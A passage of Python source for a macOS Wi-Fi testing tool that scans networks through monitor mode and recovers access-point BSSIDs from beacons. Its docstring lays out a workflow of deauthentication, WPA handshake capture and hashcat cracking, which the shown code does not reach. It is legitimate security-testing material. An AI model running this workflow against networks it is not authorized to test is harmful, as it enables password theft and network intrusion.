#!/usr/bin/env python3
"""
AirJack — Wi-Fi security testing tool for macOS.

Workflow
--------
1. Request CoreLocation permission (required to read BSSIDs on macOS 14+).
2. Scan nearby networks via CoreWLAN and present an interactive selection table.
3. Disassociate from the current network, tune the interface to the target channel.
4. Launch AirSnare (capture backend) via sudo to capture a WPA/WPA2 handshake.
5. Convert the pcap to hashcat-22000 format with hcxpcapngtool.
6. Run hashcat for dictionary, brute-force or manual cracking.
7. Optionally clean up sensitive capture files.

Platform requirements
---------------------
macOS 14 (Sonoma) or later — uses CoreWLAN and CoreLocation.
Python 3.8+ (uses walrus operator style; f-strings since 3.6).

macOS-version notes
-------------------
• macOS 14 / 15: CoreWLAN stable; Location Services changes on 15+ may cause
  BSSID:None for networks if the calling process is not /usr/bin/python3 (see
  the venv warning emitted at startup).
• macOS 26+: airport utility expected to be removed; CoreWLAN API changes
  possible. The code guards against both by using CoreWLAN as the primary path
  and airport only as a fallback.
• Apple Silicon (arm64): pcap_inject() is not supported on the built-in Wi-Fi
  adapter — deauthentication (active mode) will fail. Use passive mode (-n) or
  an external USB adapter.

External tools required
-----------------------
  airsnare        WPA handshake capture  (brew tap rtulke/airsnare && brew install airsnare)
  hcxpcapngtool   pcap → hashcat format  (brew install hcxtools)
  hashcat         WPA cracking           (brew install hashcat)

Legal notice
------------
For educational purposes and security testing of networks you own or have
explicit written permission to test. Unauthorized access is illegal.
"""

import queue
import signal
import subprocess
import re
import argparse
import os
import sys
import logging
import configparser
import shutil
import platform
import threading
import time
import json
import csv
import tempfile
from datetime import datetime
from os.path import expanduser, join, exists, dirname, abspath
from time import sleep
from typing import List, Dict, Tuple, Optional, Any

BASE_DIR = dirname(abspath(__file__))
__version__ = "2.0.0"


def _ensure_macos_frameworks() -> None:
    """Re-exec with a system Python when the current one lacks CoreWLAN.

    Running ``./airjack.py`` directly uses whatever ``python3`` the shebang
    resolves to first on PATH — often a python.org/Homebrew build without the
    PyObjC macOS frameworks, which then fails at ``import CoreWLAN``. The
    ``./airjack`` launcher avoids this, but a direct call should not punish the
    user: if a system interpreter (e.g. /usr/bin/python3) can import CoreWLAN,
    transparently hand off to it. The AIRJACK_REEXEC sentinel prevents loops.
    """
    if os.environ.get("AIRJACK_REEXEC") == "1" or sys.platform != "darwin":
        return
    try:
        import CoreWLAN  # noqa: F401  (probe only; real import is below)
        return  # current interpreter already has the frameworks
    except ImportError:
        pass
    for cand in ("/usr/bin/python3",):
        if (not os.path.exists(cand)
                or os.path.realpath(cand) == os.path.realpath(sys.executable)):
            continue
        try:
            has_fw = subprocess.run(
                [cand, "-c", "import CoreWLAN"],
                capture_output=True, timeout=30).returncode == 0
        except Exception:
            has_fw = False
        if has_fw:
            script = abspath(__file__)
            print(f"[INFO] '{sys.executable}' lacks the macOS Wi-Fi frameworks; "
                  f"re-launching with {cand}...", flush=True)
            env = dict(os.environ, AIRJACK_REEXEC="1")
            os.execve(cand, [cand, script] + sys.argv[1:], env)
    # No suitable interpreter found — fall through to the informative error.


def _fix_sudo_home() -> None:
    """On Linux under sudo, make ``~`` resolve to the invoking user's home.

    Linux capture needs root (raw 802.11 sockets for scapy; RFMON for the
    external backends), so AirJack is run with sudo there — unlike macOS, which
    must stay unprivileged. But sudo on Debian resets ``HOME`` to ``/root``,
    which would send tool-path detection (~/zizzania, ~/airsnare, ~/hashcat),
    config discovery (~/.airjack.conf) and the vendor DB to root's home instead
    of the user's. Resolve the real home from ``SUDO_USER`` and restore it so
    every ``expanduser('~')`` is correct. No-op on macOS and when not run via
    sudo.
    """
    if sys.platform == "darwin":
        return
    sudo_user = os.environ.get("SUDO_USER")
    if not sudo_user or sudo_user == "root":
        return
    try:
        import pwd
        home = pwd.getpwnam(sudo_user).pw_dir
    except (KeyError, ImportError):
        return
    if home and os.path.isdir(home):
        os.environ["HOME"] = home


_ensure_macos_frameworks()

# prettytable / pyfiglet are pure-Python and cross-platform: always required.
try:
    from prettytable import PrettyTable
    from pyfiglet import Figlet
except ImportError as e:
    print(f"Error: Missing required dependency: {e}")
    print("\nPlease install required packages with:")
    print("  pip3 install prettytable pyfiglet")
    sys.exit(1)

# CoreWLAN / CoreLocation / Foundation are macOS-only system frameworks.
# On macOS their absence is a real configuration error (wrong Python), so we
# show the troubleshooting guide and exit. On any other platform (Linux, etc.)
# they are expected to be absent by design — the Linux Wi-Fi backend does not
# use them — so we import them only on Darwin and otherwise leave the names as
# None. Code paths that need them are selected per-platform at runtime.
CoreWLAN = None
CoreLocation = None
NSObject = NSRunLoop = NSDate = None
_MACOS_FRAMEWORKS = False
if sys.platform == "darwin":
    try:
        import CoreWLAN
        import CoreLocation
        from Foundation import NSObject, NSRunLoop, NSDate
        _MACOS_FRAMEWORKS = True
    except ImportError as e:
        print(f"Error: Missing required dependency: {e}")
        print("\n=== Troubleshooting Guide ===")
        print("\nCoreWLAN and CoreLocation are macOS system frameworks.")
        print("They cannot be installed via pip.")
        print("\nPossible causes:")
        print("1. You are using a non-system Python (e.g., from python.org or Homebrew)")
        print("\nSolution:")
        print("- Easiest: start via the launcher instead: ./airjack")
        print("- Or use the system Python directly: /usr/bin/python3 airjack.py")
        print("- Or install PyObjC to access macOS frameworks:")
        print("  pip3 install pyobjc-framework-CoreWLAN pyobjc-framework-CoreLocation")
        print("\nExample:")
        print("  /usr/bin/python3 -m pip install prettytable pyfiglet")
        print("  /usr/bin/python3 airjack.py")
        sys.exit(1)


# Optional: rich provides a nicer terminal UI (colored tables, panels).
# It is deliberately NOT a hard requirement — when rich is unavailable the
# tool falls back to plain output and PrettyTable, so a missing dependency
# never breaks a capture or crack. Install it with: pip3 install rich
try:
    from rich.console import Console
    from rich.panel import Panel
    from rich.table import Table as RichTable
    from rich.progress import Progress, SpinnerColumn, TextColumn, TimeElapsedColumn
    _RICH_AVAILABLE = True
except ImportError:
    _RICH_AVAILABLE = False


# The delegate subclasses NSObject, which only exists when the macOS frameworks
# are loaded. Define it on macOS; elsewhere leave a None placeholder so the
# module still imports (the Linux backend never instantiates it).
if _MACOS_FRAMEWORKS:
    class _AirJackLocationDelegate(NSObject):
        """Minimal CLLocationManager delegate.

        CoreLocation only surfaces the permission prompt and registers the
        process in the Location Services list when a delegate is set *and* the
        owning thread's run loop is being serviced. The callback body can stay
        empty — its mere presence, combined with a running run loop (see
        request_location_permission), is what lets macOS present the prompt and
        create the Location Services entry. Without this, requestWhenInUse...
        returns silently and nothing ever appears (issue #11).
        """

        def locationManagerDidChangeAuthorization_(self, manager):
            pass
else:
    _AirJackLocationDelegate = None


# ---------------------------------------------------------------------------
# macOS 15+/26 BSSID recovery via monitor mode
# ---------------------------------------------------------------------------
# On macOS 15 (Sequoia) and 26 (Tahoe) CoreWLAN redacts CWNetwork.bssid() to
# None for command-line processes even when Location Services report the
# process as authorized: BSSID exposure is additionally gated behind a real,
# signed .app bundle, which a terminal-launched script can never satisfy. SSID,
# RSSI and channel still come through — only the BSSID is stripped.
#
# We recover the BSSIDs the way any passive scanner does: put the Wi-Fi card
# into monitor mode (RFMON) with tcpdump, hop across the channels CoreWLAN
# already reported as in use, and read the BSSID straight out of the 802.11
# beacon / probe-response headers. This path does not touch Location Services.
# It needs root (RFMON + channel tuning), so the unprivileged main process
# re-invokes this file under `sudo ... --mon-bssid-scan` and reads back a JSON
# list of {bssid, ssid, channel}. See WiFiCracker._recover_bssids_via_monitor.

def _freq_to_channel(freq):
    """Map a radiotap channel frequency in MHz to an 802.11 channel number."""
    if not freq:
        return None
    if 2412 <= freq <= 2472:
        return (freq - 2407) // 5
    if freq == 2484:
        return 14
    if 5000 <= freq <= 5900:
        return (freq - 5000) // 5
    if 5955 <= freq <= 7115:            # 6 GHz (Wi-Fi 6E)
        return (freq - 5950) // 5
    return None


def _parse_beacon(pkt):
    """Extract (bssid, ssid_or_None, channel_or_None, rssi_or_None) from a frame.

    Returns None if the frame carries no usable BSSID.
    """
    from scapy.layers.dot11 import Dot11, Dot11Elt, RadioTap
    # Drop frames the radio flagged with a bad FCS: they parse into garbage
    # (bogus BSSIDs / oversized SSID elements) and pollute the results.
    try:
        rt = pkt.getlayer(RadioTap)
        flags = getattr(rt, "Flags", None)
        if flags is not None and ("BadFCS" in flags or int(flags) & 0x40):
            return None
    except Exception:
        pass

    d = pkt.getlayer(Dot11)
    if d is None or not d.addr3:
        return None
    bssid = d.addr3.lower()
    if bssid in ("ff:ff:ff:ff:ff:ff", "00:00:00:00:00:00"):
        return None
    ssid = None
    channel = None
    el = pkt.getlayer(Dot11Elt)
    while isinstance(el, Dot11Elt):
        if el.ID == 0 and ssid is None:                 # SSID element
            raw = bytes(el.info)
            if len(raw) > 32:                           # malformed IE (spec max 32)
                return None
            if raw and any(b != 0 for b in raw):        # skip hidden (all-null)
                try:
                    ssid = raw.decode("utf-8", "replace")
                except Exception:
                    ssid = None
        elif el.ID == 3 and len(el.info) >= 1:          # DS Parameter Set
            channel = el.info[0]
        elif el.ID == 61 and len(el.info) >= 1 and channel is None:  # HT Operation
            channel = el.info[0]
        el = el.payload.getlayer(Dot11Elt)
    if channel is None:
        try:
            channel = _freq_to_channel(getattr(pkt.getlayer(RadioTap), "ChannelFrequency", None))
        except Exception:
            channel = None
    rssi = None
    try:
        sig = getattr(pkt.getlayer(RadioTap), "dBm_AntSignal", None)
        if sig is not None:
            rssi = int(sig)
    except Exception:
        rssi = None
    return bssid, ssid, channel, rssi


# Upper bound for the capture wait, so a typo like "9999w" cannot wedge the
# interface in RFMON for weeks. Two weeks is already far beyond any realistic
# handshake-capture session.
MAX_CAPTURE_SECONDS = 14 * 24 * 3600  # 2 weeks


def parse_duration(text, default_unit="m"):
    """Parse a human duration like "10m", "3h", "1d", "2w" into seconds.

    A bare number is interpreted in ``default_unit`` (minutes by default), so
    "10" means ten minutes. Accepts an optional single unit suffix:
    s(econds), m(inutes), h(ours), d(ays), w(eeks). Case-insensitive, leading
    "+" and surrounding whitespace are tolerated.

    Returns the duration in seconds (clamped to [1, MAX_CAPTURE_SECONDS]), or
    None if the input cannot be parsed.
    """
    if text is None:
        return None
    s = str(text).strip().lower().lstrip("+")
    if not s:
        return None
    units = {"s": 1, "m": 60, "h": 3600, "d": 86400, "w": 604800}
    unit = default_unit
    if s[-1] in units:
        unit, s = s[-1], s[:-1].strip()
    try:
        value = float(s)
    except ValueError:
        return None
    if value <= 0:
        return None
    seconds = int(round(value * units[unit]))
    return max(1, min(seconds, MAX_CAPTURE_SECONDS))


def format_duration(seconds):
    """Render a second count as a compact human string (e.g. 600 -> "10m")."""
    for unit, suffix in ((604800, "w"), (86400, "d"), (3600, "h"), (60, "m")):
        if seconds >= unit and seconds % unit == 0:
            return f"{seconds // unit}{suffix}"
    return f"{seconds}s"


def monitor_bssid_scan(interface="en0", channels=None, dwell=0.5, rounds=2,
                       max_seconds=45):
    """Recover BSSIDs via RFMON. MUST run as root. Returns [{bssid,ssid,channel}].

    Args:
        interface:  Wi-Fi interface (e.g. "en0").
        channels:   list of channel numbers to hop; if empty, discovered via a
                    CoreWLAN scan and then a sensible default set.
        dwell:      seconds to linger on each channel per pass.
        rounds:     number of passes over the channel list.
        max_seconds: hard cap on the capture phase.
    """
    client = CoreWLAN.CWWiFiClient.sharedWiFiClient()
    iface = client.interfaceWithName_(interface) or client.interface()
    if iface is None:
        return []

    if not channels:
        scan, _err = iface.scanForNetworksWithName_error_(None, None)
        seen = set()
        for n in (scan or []):
            cw = n.wlanChannel()
            if cw:
                seen.add(cw.channelNumber())
        channels = sorted(seen) or [1, 6, 11, 36, 40, 44, 48, 149, 153, 157, 161]

    # Resolve channel numbers to CWChannel objects (one per number, first wins).
    by_num = {}
    for cw in (iface.supportedWLANChannels() or []):
        num = cw.channelNumber()
        if num in channels and num not in by_num:
            by_num[num] = cw
    targets = [by_num[n] for n in channels if n in by_num]
    if not targets:
        return []

    # Create the capture file securely: root writes to it via tcpdump -w, so a
    # predictable mktemp() path in world-writable /tmp is a symlink/TOCTOU risk.
    fd, pcap = tempfile.mkstemp(suffix=".pcap", dir="/tmp")
    os.close(fd)
    proc = subprocess.Popen(
        ["/usr/sbin/tcpdump", "-I", "-i", interface, "-y", "IEEE802_11_RADIO",
         "-w", pcap, "-U", "-s", "512"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1.2)
    if proc.poll() is not None:                 # tcpdump failed to enter RFMON
        try:
            os.unlink(pcap)
        except OSError:
            pass
        return []

    # Free the card only now that RFMON is confirmed up, so a doomed attempt
    # (e.g. no BPF access) does not needlessly drop the user's Wi-Fi.
    try:
        iface.disassociate()
    except Exception:
        pass

    start = time.time()
    try:
        for _ in range(rounds):
            for cw in targets:
                iface.setWLANChannel_error_(cw, None)
                time.sleep(dwell)
                if time.time() - start > max_seconds:
                    raise TimeoutError
    except TimeoutError:
        pass
    finally:
        proc.send_signal(signal.SIGINT)
        try:
            proc.wait(timeout=5)
        except Exception:
            proc.kill()

    from scapy.all import rdpcap
    from scapy.layers.dot11 import Dot11Beacon, Dot11ProbeResp
    try:
        pkts = rdpcap(pcap)
    except Exception:
        pkts = []
    finally:
        try:
            os.unlink(pcap)
        except Exception:
            pass

    found = {}
    for p in pkts:
        if not (p.haslayer(Dot11Beacon) or p.haslayer(Dot11ProbeResp)):
            continue
        parsed = _parse_beacon(p)
        if not parsed:
            continue
        bssid, ssid, channel, rssi = parsed
        e = found.get(bssid)
        if e is None:
            e = {"bssid": bssid, "ssid": ssid, "channel": channel,
                 "rssi": rssi, "count": 0}
            found[bssid] = e
        e["count"] += 1
        if ssid and not e["ssid"]:
            e["ssid"] = ssid
        if channel and not e["channel"]:
            e["channel"] = channel
        if rssi is not None and (e["rssi"] is None or rssi > e["rssi"]):
            e["rssi"] = rssi          # keep the strongest sample
    return list(found.values())


def _run_mon_bssid_scan_cli(args):
    """Internal subcommand: run monitor_bssid_scan and print a single JSON line.

    Everything else must stay off stdout so the parent can json.loads() it.
    """
    interface = args.interface or "en0"
    channels = None
    if args.mon_channels:
        try:
            channels = [int(x) for x in args.mon_channels.split(",") if x.strip()]
        except ValueError:
            channels = None
    try:
        results = monitor_bssid_scan(interface=interface, channels=channels)
        print(json.dumps({"ok": True, "bssids": results}))
        return 0
    except Exception as e:
        print(json.dumps({"ok": False, "error": str(e), "bssids": []}))
        return 1


# --- macOS 15+ Virtual Environment Warning ---
def check_macos_venv_issue():
    """Check if running in venv on macOS 15+ and warn user."""
    # Never prompt during the internal, sudo-reinvoked monitor-mode subcommand:
    # its stdout must stay a single JSON line and it must not block on input().
    if '--mon-bssid-scan' in sys.argv:
        return
    # Check if we're on macOS
    if platform.system() != 'Darwin':
        return

    # Check macOS version
    try:
        macos_version = platform.mac_ver()[0]
        major_version = int(macos_version.split('.')[0])

        # macOS 15+ (Sequoia)
        if major_version >= 15:
            # Check if running in virtual environment
            in_venv = hasattr(sys, 'real_prefix') or (
                hasattr(sys, 'base_prefix') and sys.base_prefix != sys.prefix
            )

            if in_venv:
                print("\n" + "="*70)
                print("⚠️  WARNING: Virtual Environment on macOS 15+ Detected")
                print("="*70)
                print("\nmacOS 15+ has Location Services issues with virtual environments.")
                print("You may see 'BSSID: None' for all networks.\n")
                print("RECOMMENDED: Use system Python instead:")
                print(f"  /usr/bin/python3 {' '.join(sys.argv)}")
                print("\nPress Enter to continue anyway, or Ctrl+C to abort...")
                print("="*70 + "\n")

                try:
                    input()
                except KeyboardInterrupt:
                    print("\nAborted by user.")
                    sys.exit(0)
    except Exception:
        # If we can't determine version, skip warning
        pass


# Check for macOS 15+ venv issue early
check_macos_venv_issue()


# --- Tool Path Detection Helpers ---

def find_tool_path(tool_name: str, manual_locations: List[str] = None) -> Optional[str]:
    """
    Smart detection for external tool paths.

    Checks in order:
    1. System PATH (via which/shutil.which) - Homebrew installations
    2. Manual build locations (~/tool_name/...)
    3. Common macOS locations

    Args:
        tool_name: Name of the tool (e.g., 'hashcat', 'airsnare')
        manual_locations: Optional list of additional paths to check

    Returns:
        Full path to tool if found, None otherwise
    """
    # 1. Check system PATH first (Homebrew installations)
    path_result = shutil.which(tool_name)
    if path_result and os.path.isfile(path_result) and os.access(path_result, os.X_OK):
        return path_result

    # 2. Check manual build locations
    manual_paths = manual_locations or []

    # Add common manual build locations
    if tool_name == 'hashcat':
        manual_paths.extend([
            join(expanduser('~'), 'hashcat', 'hashcat'),
            join(expanduser('~'), 'hashcat', 'bin', 'hashcat'),
            '/usr/local/bin/hashcat',
        ])
    elif tool_name == 'airsnare':
        manual_paths.extend([
            join(expanduser('~'), 'airsnare', 'build', 'airsnare'),
            join(expanduser('~'), 'airsnare', 'src', 'airsnare'),
            join(expanduser('~'), 'airsnare', 'airsnare'),
            '/usr/local/bin/airsnare',
        ])
    elif tool_name == 'zizzania':
        manual_paths.extend([
            join(expanduser('~'), 'zizzania', 'src', 'zizzania'),
            '/usr/local/bin/zizzania',
        ])
    elif tool_name == 'hcxpcapngtool':
        manual_paths.extend([
            '/usr/local/bin/hcxpcapngtool',
        ])

    # 3. Check each manual location
    for path in manual_paths:
        if os.path.isfile(path) and os.access(path, os.X_OK):
            return path

    # 4. Common Homebrew locations (fallback if shutil.which didn't find it)
    homebrew_locations = [
        '/opt/homebrew/bin',  # Apple Silicon
        '/usr/local/bin',     # Intel Mac
    ]

    for brew_dir in homebrew_locations:
        full_path = join(brew_dir, tool_name)
        if os.path.isfile(full_path) and os.access(full_path, os.X_OK):
            return full_path

    return None


def detect_wifi_interface_mac() -> Optional[str]:
    """Detect a usable Wi-Fi interface on macOS."""
    # Prefer CoreWLAN
    try:
        if platform.system() == "Darwin":
            client = CoreWLAN.CWWiFiClient.sharedWiFiClient()
            iface = client.interface()
            if iface and iface.interfaceName():
                return str(iface.interfaceName())
    except Exception:
        pass

    # Fallback: networksetup parsing
    try:
        output = subprocess.check_output(
            ["networksetup", "-listallhardwareports"], text=True
        )
        lines = output.splitlines()
        for i, line in enumerate(lines):
            if "Hardware Port: Wi-Fi" in line or "Hardware Port: AirPort" in line:
                # Next line typically: Device: en0
                if i + 1 < len(lines) and "Device:" in lines[i + 1]:
                    return lines[i + 1].split("Device:")[-1].strip()
    except Exception:
        pass

    # Fallback: common defaults
    for candidate in ("en0", "en1"):
        try:
            subprocess.check_call(["ifconfig", candidate], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return candidate
        except Exception:
            continue
    return None


def list_wifi_interfaces_mac() -> List[str]:
    """List Wi-Fi-capable interfaces on macOS.

    CoreWLAN's own interface names come first (these are the only ones that can
    actually be scanned via CoreWLAN), followed by Wi-Fi hardware ports from
    networksetup, de-duplicated in order.
    """
    interfaces: List[str] = []

    # CoreWLAN-known interfaces — authoritative for scanning.
    try:
        if platform.system() == "Darwin":
            names = CoreWLAN.CWWiFiClient.sharedWiFiClient().interfaceNames()
            for name in (names or []):
                if name and name not in interfaces:
                    interfaces.append(str(name))
    except Exception:
        pass

    try:
        output = subprocess.check_output(
            ["networksetup", "-listallhardwareports"], text=True
        )
        lines = output.splitlines()
        for i, line in enumerate(lines):
            if "Hardware Port: Wi-Fi" in line or "Hardware Port: AirPort" in line:
                if i + 1 < len(lines) and "Device:" in lines[i + 1]:
                    iface = lines[i + 1].split("Device:")[-1].strip()
                    if iface and iface not in interfaces:
                        interfaces.append(iface)
    except Exception:
        pass
    # Fallback: probe common names
    for candidate in ("en0", "en1"):
        if candidate not in interfaces:
            try:
                subprocess.check_call(["ifconfig", candidate], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                interfaces.append(candidate)
            except Exception:
                continue
    return interfaces


def list_interfaces_report() -> int:
    """Print detected Wi-Fi interfaces and whether CoreWLAN can scan each.

    A quick diagnostic so the user can confirm a card (e.g. a second adapter)
    is recognised before running a full scan/capture. Returns a process exit
    code (0 on success).
    """
    try:
        client = CoreWLAN.CWWiFiClient.sharedWiFiClient()
    except Exception:
        client = None

    cw_names = set()
    default_name = None
    if client is not None:
        try:
            cw_names = {str(n) for n in (client.interfaceNames() or [])}
        except Exception:
            cw_names = set()
        try:
            default_iface = client.interface()
            default_name = default_iface.interfaceName() if default_iface else None
        except Exception:
            default_name = None

    interfaces = list_wifi_interfaces_mac()
    if not interfaces:
        print("No Wi-Fi interfaces detected.")
        return 1

    print("\nDetected Wi-Fi interfaces:\n")
    header = f"  {'Device':<8} {'CoreWLAN scan':<14} {'Current SSID':<24} Notes"
    print(header)
    print("  " + "-" * (len(header) - 2))
    for name in interfaces:
        scannable = name in cw_names
        ssid = ""
        if scannable and client is not None:
            try:
                iface = client.interfaceWithName_(name)
                ssid = (iface.ssid() if iface else None) or ""
            except Exception:
                ssid = ""
        notes = []
        if name == default_name:
            notes.append("default")
        if not scannable:
            notes.append("not CoreWLAN-exposed (USB adapters often lack a macOS driver)")
        print(f"  {name:<8} {'yes' if scannable else 'no':<14} "
              f"{ssid:<24} {', '.join(notes)}")

    print("\nNotes:")
    print("  • 'CoreWLAN scan: yes' means the card can be scanned/associated via")
    print("    CoreWLAN — pass it with  -i <device>  (e.g. -i en1).")
    print("  • 'no' means CoreWLAN cannot see it; scanning it is not possible on")
    print("    macOS without a native driver.")
    return 0


def is_executable(path: str) -> bool:
    return path is not None and os.path.isfile(path) and os.access(path, os.X_OK)


def get_default_tool_paths() -> Dict[str, str]:
    """
    Get default paths for all required tools.

    Returns:
        Dictionary with detected or default paths for each tool
    """
    paths = {}

    # Detect hashcat
    hashcat_path = find_tool_path('hashcat')
    paths['hashcat_path'] = hashcat_path or join(expanduser('~'), 'hashcat', 'hashcat')

    # Detect capture backends
    zizzania_path = find_tool_path('zizzania', manual_locations=[
        join(BASE_DIR, 'zizzania', 'src', 'zizzania')
    ])
    airsnare_path = find_tool_path('airsnare', manual_locations=[
        join(BASE_DIR, 'airsnare', 'src', 'airsnare')
    ])

    paths['zizzania_path'] = zizzania_path or join(expanduser('~'), 'zizzania', 'src', 'zizzania')
    paths['airsnare_path'] = airsnare_path or join(expanduser('~'), 'airsnare', 'src', 'airsnare')

    return paths


class ConfigManager:
    """Manages configuration file operations."""
    
    DEFAULT_USER_CONFIG = "~/.airjack.conf"
    DEFAULT_SYSTEM_CONFIG = "/etc/airjack.conf"
    
    def __init__(self):
        """Initialize the config manager."""
        self.config = configparser.ConfigParser()
        
    def create_default_config(self, config_path: str) -> bool:
        """Create a default configuration file.

        Args:
            config_path: Path where to create the config file

        Returns:
            bool: True if successful, False otherwise
        """
        config_path = os.path.expanduser(config_path)

        # Detect tool paths intelligently
        detected_paths = get_default_tool_paths()

        # Create default config
        self.config["General"] = {
            "capture_file": "capture.pcap",
            "hashcat_file": "capture.hc22000",
            "auth_timeout": "60",
            "capture_timeout": "10m",
            "cleanup": "false",
        }

        # Use detected paths (Homebrew-first, then manual build fallback)
        self.config["Paths"] = {
            "hashcat_path": detected_paths['hashcat_path'],
            "airsnare_path": detected_paths['airsnare_path'],
            "zizzania_path": detected_paths['zizzania_path'],
            "capture_tool": "airsnare" if find_tool_path('airsnare') else "zizzania",
        }
        
        self.config["Defaults"] = {
            "interface": "",
            "deauth": "false",
            "optimize": "false",
            "verbose": "false",
        }
        
        # dirname("filename") returns "" when no directory component is given.
        # os.makedirs("") raises FileNotFoundError, so fall back to "." (CWD).
        config_dir = dirname(config_path) or '.'
        os.makedirs(config_dir, exist_ok=True)
        
        # Write config
        try:
            with open(config_path, 'w') as configfile:
                self.config.write(configfile)
            return True
        except Exception as e:
            print(f"Error creating config file: {e}")
            return False
    
    def load_config(self, config_path: Optional[str] = None) -> Dict[str, Any]:
        """Load configuration from file.
        
        Args:
            config_path: Path to config file or None to use default locations
            
        Returns:
            dict: Configuration as a dictionary
        """
        config_dict = {}
        config_loaded = False
        
        # Try specified config path if provided
        if config_path:
            expanded_path = os.path.expanduser(config_path)
            if os.path.exists(expanded_path):
                try:
                    self.config.read(expanded_path)
                    config_loaded = True
                except Exception as e:
                    print(f"Error loading config from {expanded_path}: {e}")
        
        # Try default locations if no config loaded yet
        if not config_loaded and not config_path:
            user_config = os.path.expanduser(self.DEFAULT_USER_CONFIG)
            system_config = self.DEFAULT_SYSTEM_CONFIG
            
            config_files = []
            if os.path.exists(system_config):
                config_files.append(system_config)
            if os.path.exists(user_config):
                config_files.append(user_config)
                
            if config_files:
                self.config.read(config_files)
                config_loaded = True
        
        # Convert config to dictionary
        if config_loaded:
            for section in self.config.sections():
                for key, value in self.config[section].items():
                    config_dict[key] = value
        
        return config_dict


class ReportGenerator:
    """Generates comprehensive reports for the security test."""

    def __init__(self, args: argparse.Namespace):
        """Initialize the report generator.

        Args:
            args: Command-line arguments
        """
        self.args = args
        self.log = logging.getLogger('airjack')
        self.report_data = {
            'timestamp': datetime.now().isoformat(),
            'dry_run': getattr(args, 'dry_run', False),
            'networks_scanned': 0,
            'target_network': {},
            'capture_info': {},
            'cracking_info': {},
            'recommendations': []
        }

    def add_network_data(self, networks: List[Dict[str, Any]]) -> None:
        """Add network scan data to the report.

        Args:
            networks: List of scanned networks
        """
        self.report_data['networks_scanned'] = len(networks)
        self.report_data['networks'] = [{
            'ssid': n['ssid'],
            'bssid': n['bssid'],
            'rssi': n['rssi'],
            'channel': n['channel_number'],
            'security': n['security'],
            'is_wpa3': n.get('is_wpa3', False),
            'last_seen': n.get('last_seen', datetime.now().isoformat())
        } for n in networks]

        # Add security assessment
        wpa2_networks = sum(1 for n in networks if 'wpa2' in n['security'].lower() and not n.get('is_wpa3', False))
        wpa3_networks = sum(1 for n in networks if n.get('is_wpa3', False))
        weak_networks = sum(1 for n in networks if 'wep' in n['security'].lower() or 'open' in n['security'].lower())

        self.report_data['network_security_assessment'] = {
            'wpa2_networks': wpa2_networks,
            'wpa3_networks': wpa3_networks,
            'weak_networks': weak_networks
        }

        # Add recommendations
        if weak_networks > 0:
            self.report_data['recommendations'].append({
                'severity': 'High',
                'description': f'Found {weak_networks} networks with weak security (WEP or Open). These should be upgraded immediately.'
            })

        if wpa2_networks > 0:
            self.report_data['recommendations'].append({
                'severity': 'Medium',
                'description': f'Found {wpa2_networks} networks using WPA2. Consider upgrading to WPA3 for better security.'
            })

    def set_target_network(self, network: Dict[str, Any]) -> None:
        """Set target network information.

        Args:
            network: Target network information
        """
        self.report_data['target_network'] = {
            'ssid': network['ssid'],
            'bssid': network['bssid'],
            'security': network['security'],
            'channel': network['channel_number'],
            'is_wpa3': network.get('is_wpa3', False)
        }

    def add_capture_info(self, capture_file: str, hashcat_file: str, duration: float) -> None:
        """Add handshake capture information.

        Args:
            capture_file: Path to capture file
            hashcat_file: Path to hashcat file
            duration: Capture duration in seconds
        """
        self.report_data['capture_info'] = {
            'capture_file': capture_file,
            'hashcat_file': hashcat_file,
            'duration': duration,
            'capture_time': datetime.now().isoformat()
        }

    def add_cracking_result(self, method: str, password: str = None, duration: float = None) -> None:
        """Add password cracking results.

        Args:
            method: Cracking method used
            password: Found password or None
            duration: Cracking duration in seconds
        """
        self.report_data['cracking_info'] = {
            'method': method,
            'password_found': password is not None,
            'password': password,
            'duration': duration,
            'timestamp': datetime.now().isoformat()
        }

        # Add recommendations based on password strength
        if password:
            password_strength = self._assess_password_strength(password)
            self.report_data['cracking_info']['password_strength'] = password_strength

            if password_strength['score'] < 3:
                self.report_data['recommendations'].append({
                    'severity': 'High',
                    'description': f'The network password was successfully cracked and has a weak strength score of {password_strength["score"]}/5. Use a stronger password with more complexity.'
                })
            elif password_strength['score'] == 3:
                self.report_data['recommendations'].append({
                    'severity': 'Medium',
                    'description': 'The network password has medium strength. Consider using a longer password with more complexity.'
                })

    def _assess_password_strength(self, password: str) -> Dict[str, Any]:
        """Assess the strength of a password.

        Args:
            password: Password to assess

        Returns:
            Dict[str, Any]: Strength assessment
        """
        # Simple password strength assessment
        length = len(password)
        has_upper = any(c.isupper() for c in password)
        has_lower = any(c.islower() for c in password)
        has_digit = any(c.isdigit() for c in password)
        has_special = any(not c.isalnum() for c in password)

        # Count character types
        char_types = sum([has_upper, has_lower, has_digit, has_special])

        # Calculate score (0-5)
        score = 0

        # Length contributes up to 2 points
        if length >= 8:
            score += 1
        if length >= 12:
            score += 1

        # Character types contribute up to 2 points
        if char_types >= 2:
            score += 1
        if char_types >= 3:
            score += 1

        # Bonus point for length >= 16 and all character types
        if length >= 16 and char_types == 4:
            score += 1

        return {
            'score': score,
            'length': length,
            'has_uppercase': has_upper,
            'has_lowercase': has_lower,
            'has_digits': has_digit,
            'has_special': has_special,
            'char_types': char_types
        }

    def generate_report(self) -> str:
        """Generate a security report.

        Returns:
            str: Path to generated report
        """
        if not self.args.export_format:
            self.log.info("No export format specified, skipping report generation.")
            return None

        self.log.info("Generating security report...")

        # Get export format and path
        export_format = self.args.export_format.lower()
        export_dir = getattr(self.args, 'report_path', os.getcwd())
        os.makedirs(os.path.expanduser(export_dir), exist_ok=True)

        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        export_path = os.path.join(os.path.expanduser(export_dir), f"airjack_report_{timestamp}")

        # Add general info
        self.report_data['airjack_version'] = __version__
        self.report_data['generation_time'] = datetime.now().isoformat()
        self.report_data['summary'] = self._generate_summary()

        # Export based on format
        if export_format == 'json':
            export_path += '.json'
            with open(export_path, 'w') as f:
                json.dump(self.report_data, f, indent=2)

        elif export_format == 'csv':
            export_path += '.csv'

            # Create a flattened version for CSV
            flat_data = self._flatten_report_data()

            with open(export_path, 'w', newline='') as f:
                writer = csv.DictWriter(f, fieldnames=flat_data.keys())
                writer.writeheader()
                writer.writerow(flat_data)

        elif export_format == 'txt':
            export_path += '.txt'

            with open(export_path, 'w') as f:
                f.write(self._generate_text_report())

        elif export_format == 'html':
            export_path += '.html'

            with open(export_path, 'w') as f:
                f.write(self._generate_html_report())

